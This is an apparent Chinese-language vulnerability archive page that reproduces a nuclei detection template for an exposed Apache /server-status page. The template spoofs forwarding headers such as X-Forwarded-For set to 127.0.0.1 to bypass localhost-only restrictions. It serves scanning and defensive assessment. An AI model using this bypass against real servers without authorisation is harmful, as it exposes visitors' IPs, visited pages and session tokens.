---
title: 'apache-server-status-localhost: Server Status Disclosure'
cve: ''
severity: 低危
type: ''
vendor: apache
product: Apache Server Status
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/apache/apache-server-status-localhost.yaml
biupoc_url: https://poc.biu.life/ti/Dzgz6EFrIKqMPKKz1S3X2H5ljS6mH5278K8LfXXT7VSuCC7XDU7HtFNLMbjnYJzIcuNkhQUx281GclXPiZ0U4VLbVAFsWTcyow
references:
- https://httpd.apache.org/docs/2.4/mod/mod_status.html
- https://support.alertlogic.com/hc/en-us/articles/360004383932-Apache-HTTPd-mod-status-server-status-Information-Disclosure
- https://www.tenable.com/plugins/nessus/10677
- https://noorhomaid.medium.com/apache-http-server-server-status-information-disclosure-770298eb85db
- https://www.thesmartscanner.com/vulnerability-list/apache-server-status-enabled
- https://www.acunetix.com/vulnerabilities/web/apache-server-status-detected/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.0
- https://serverfault.com/questions/929951/virtual-host-preventing-server-status-directive
- https://stackoverflow.com/questions/33572945/apache-httpd-limit-server-status-to-localhost
- https://www.invicti.com/web-vulnerability-scanner/vulnerabilities/apache-server-status-detected
---

# apache-server-status-localhost: Server Status Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Dzgz6EFrIKqMPKKz1S3X2H5ljS6mH5278K8LfXXT7VSuCC7XDU7HtFNLMbjnYJzIcuNkhQUx281GclXPiZ0U4VLbVAFsWTcyow) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：Apache Server Status
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Apache Server Status page is exposed, which may contain information about pages visited by the users, their IPs or sensitive information such as session tokens.

## PoC

```yaml
id: apache-server-status-localhost

info:
  name: Server Status Disclosure
  author: pdteam,geeknik,NaN-kl
  severity: low
  description: |
    Apache Server Status page is exposed, which may contain information about pages visited by the users, their IPs or sensitive information such as session tokens.
  metadata:
    max-request: 2
  tags: apache,debug,misconfig,vuln

flow: http(1) && http(2)

http:
  - method: GET
    path:
      - "{{BaseURL}}/server-status"

    matchers:
      - type: status
        status:
          - 403
          - 404
          - 401
        condition: or
        internal: true

  - method: GET
    path:
      - "{{BaseURL}}/server-status"

    headers:
      Forwarded: 127.0.0.1
      X-Client-IP: 127.0.0.1
      X-Forwarded-By: 127.0.0.1
      X-Forwarded-For: 127.0.0.1
      X-Forwarded-For-IP: 127.0.0.1
      X-Forwarded-Host: 127.0.0.1
      X-Host: 127.0.0.1
      X-Originating-IP: 127.0.0.1
      X-Remote-Addr: 127.0.0.1
      X-Remote-IP: 127.0.0.1
      X-True-IP: 127.0.0.1

    matchers:
      - type: word
        words:
          - "Apache Server Status"
          - "Server Version"
        condition: and
# digest: 4a0a00473045022100a9f527e16363569985a535290a6696fb4c577e9e5160a424dd1abdc645fb41880220197c428da9ef4d89a9090c88db88e50a9c15ed61d5759ff037fd1addcf917d53:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_apache-server-status-localhost-server-status-disclosure.yaml`](../../pocs/2025/2025_apache-server-status-localhost-server-status-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/apache/apache-server-status-localhost.yaml
- https://httpd.apache.org/docs/2.4/mod/mod_status.html
- https://support.alertlogic.com/hc/en-us/articles/360004383932-Apache-HTTPd-mod-status-server-status-Information-Disclosure
- https://www.tenable.com/plugins/nessus/10677
- https://noorhomaid.medium.com/apache-http-server-server-status-information-disclosure-770298eb85db
- https://www.thesmartscanner.com/vulnerability-list/apache-server-status-enabled
- https://www.acunetix.com/vulnerabilities/web/apache-server-status-detected/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.0
- https://serverfault.com/questions/929951/virtual-host-preventing-server-status-directive
- https://stackoverflow.com/questions/33572945/apache-httpd-limit-server-status-to-localhost
- https://www.invicti.com/web-vulnerability-scanner/vulnerabilities/apache-server-status-detected
